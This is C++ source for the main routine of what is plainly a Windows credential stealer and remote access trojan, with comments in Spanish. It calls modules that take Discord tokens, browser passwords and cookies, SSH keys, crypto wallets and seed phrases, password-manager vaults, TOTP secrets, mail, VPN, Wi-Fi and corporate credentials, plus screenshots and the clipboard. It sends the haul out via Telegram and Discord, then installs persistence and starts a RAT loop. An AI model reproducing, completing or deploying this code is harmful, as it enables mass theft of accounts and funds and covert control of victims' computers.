
#include <windows.h>
#include <gdiplus.h>
#include <iostream>

#include "config.h"
#include "modules/sysinfo.h"
#include "modules/geo.h"
#include "modules/clipboard.h"
#include "modules/screenshot.h"
#include "modules/report.h"
#include "modules/package.h"
#include "modules/dtoken.h"
#include "modules/browser.h"
#include "modules/gecko.h"
#include "modules/tgsteal.h"
#include "modules/ssh.h"
#include "modules/crypto.h"
#include "modules/exodus.h"
#include "modules/gaming.h"
#include "modules/wifi.h"
#include "modules/vpn.h"
#include "modules/mail.h"
#include "modules/passman.h"
#include "modules/totp.h"
#include "modules/corp.h"
#include "modules/rat.h"
#include "modules/telegram.h"
#include "modules/discord.h"

#pragma comment(lib, "gdiplus.lib")

int main() {
    SetConsoleOutputCP(CP_UTF8);
    bool first = ClaimRatInstance();  // false = ya hay residente

    ULONG_PTR gpToken = 0;
    Gdiplus::GdiplusStartupInput gpsi;
    Gdiplus::GdiplusStartup(&gpToken, &gpsi, nullptr);

    SysData sys = CollectSysData();
    Geo geo = FetchGeo();
    std::string clip = GetClipboard();
    std::vector<Shot> shots = CaptureScreens();
    std::vector<DiscordHit> hits = StealDiscordTokens();
    BrowserOut brow = StealBrowsers();
    StealGecko(brow);
    TgOut tg = StealTelegram();
    SshOut ssh = StealSSH();
    CryptoOut crypto = StealCrypto();
    ExodusOut exo = StealExodus();
    GamingOut gm = StealGaming(&brow);
    WifiOut wifi = StealWifi();
    VpnOut vpn = StealVpn();
    MailOut mail = StealMail();
    PassmanOut pm = StealPassman();
    TotpOut totp = StealTotp();
    CorpOut corp = StealCorp();

    std::string spark = BuildSpark(sys, geo, crypto, exo, gm, wifi, vpn, mail, pm, totp, corp);
    Package pkg = BuildPackage(sys, spark, clip, shots, hits, brow, tg, ssh, crypto, exo, gm, wifi, vpn, mail, pm, totp, corp);

    std::cout << "[*] host=" << sys.host << " user=" << sys.user
              << " shots=" << shots.size() << " clip_len=" << clip.size()
              << " items=" << ClipItems(clip) << " ip=" << geo.query
              << " discord=" << hits.size()
              << " browsers=" << brow.nbrowsers << " pw=" << brow.npw << " ck=" << brow.nck
               << " oauth=" << brow.ngoogle << " gacc=" << brow.ngoogle_acc << " gck=" << brow.ngoogle_ck
               << " tg=" << tg.nfiles
               << " ssh=" << ssh.nfiles << " keys=" << ssh.nkeys
               << " crypto=" << crypto.nwallets << "/" << crypto.nseeds << "/" << crypto.nkeys << "/" << crypto.nfiles
               << " exodus=" << (exo.unlocked ? "unlocked" : (exo.found ? "locked" : "absent"))
               << " gaming=" << gm.nsteam << "/" << gm.nepic << "/" << gm.nriot << "/" << gm.nmc << "/" << gm.nroblox << "/" << gm.nfiles
               << " wifi=" << wifi.nnets << "/" << wifi.nfiles
               << " vpn=" << vpn.nfiles
               << " mail=" << mail.naccounts << "/" << mail.nfiles
               << " vaults=" << pm.vaults.size() << "/" << pm.nfiles
               << " totp=" << totp.napps << "/" << totp.nsecrets << "/" << totp.nfiles
               << " corp=" << corp.ncreds << "/" << corp.naccounts << "/" << corp.nfiles << "\n";
    std::cout << spark << "\n" << BuildClip(clip) << "\n" << BuildTokenMsg(hits) << "\n"
              << brow.summary << "\n" << tg.summary << "\n" << ssh.summary << "\n" << crypto.summary << "\n" << exo.summary << "\n" << gm.summary << "\n"
              << wifi.summary << "\n" << vpn.summary << "\n" << mail.summary << "\n" << pm.summary << "\n" << totp.summary << "\n" << corp.summary << "\n";


    ExfilTG(spark, clip, shots, sys.host, hits, brow, tg, ssh, pkg, crypto, exo, gm, wifi, vpn, mail, pm, totp, corp);
    std::string pip = geo.query.empty() ? "n/a" : geo.query;
    if (EXFIL_DC)
        ExfilDC(spark, clip, shots, sys.host, hits, pip, sys.host + " [@" + sys.user + "]", brow, tg, ssh, pkg, crypto, exo, gm, wifi, vpn, mail, pm, totp, corp);
    else
        std::cout << "[dc] disabled by config\n";

    std::cout << "[*] rat id=" << sys.user << "@" << sys.host << "\n";
    if (!first) {
        // Lanzado por /execute (u otra via) con residente vivo:
        // ya hizo su pasada de robo+exfil arriba, sale sin entrar al loop.
        std::cout << "[*] resident already running, single pass done\n";
        if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
        return 0;
    }
    InstallRatPersistence();
    RunRat(sys.user, sys.host);  // no retorna (GDI+ sigue vivo para /shot)
    if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
    return 0;
}
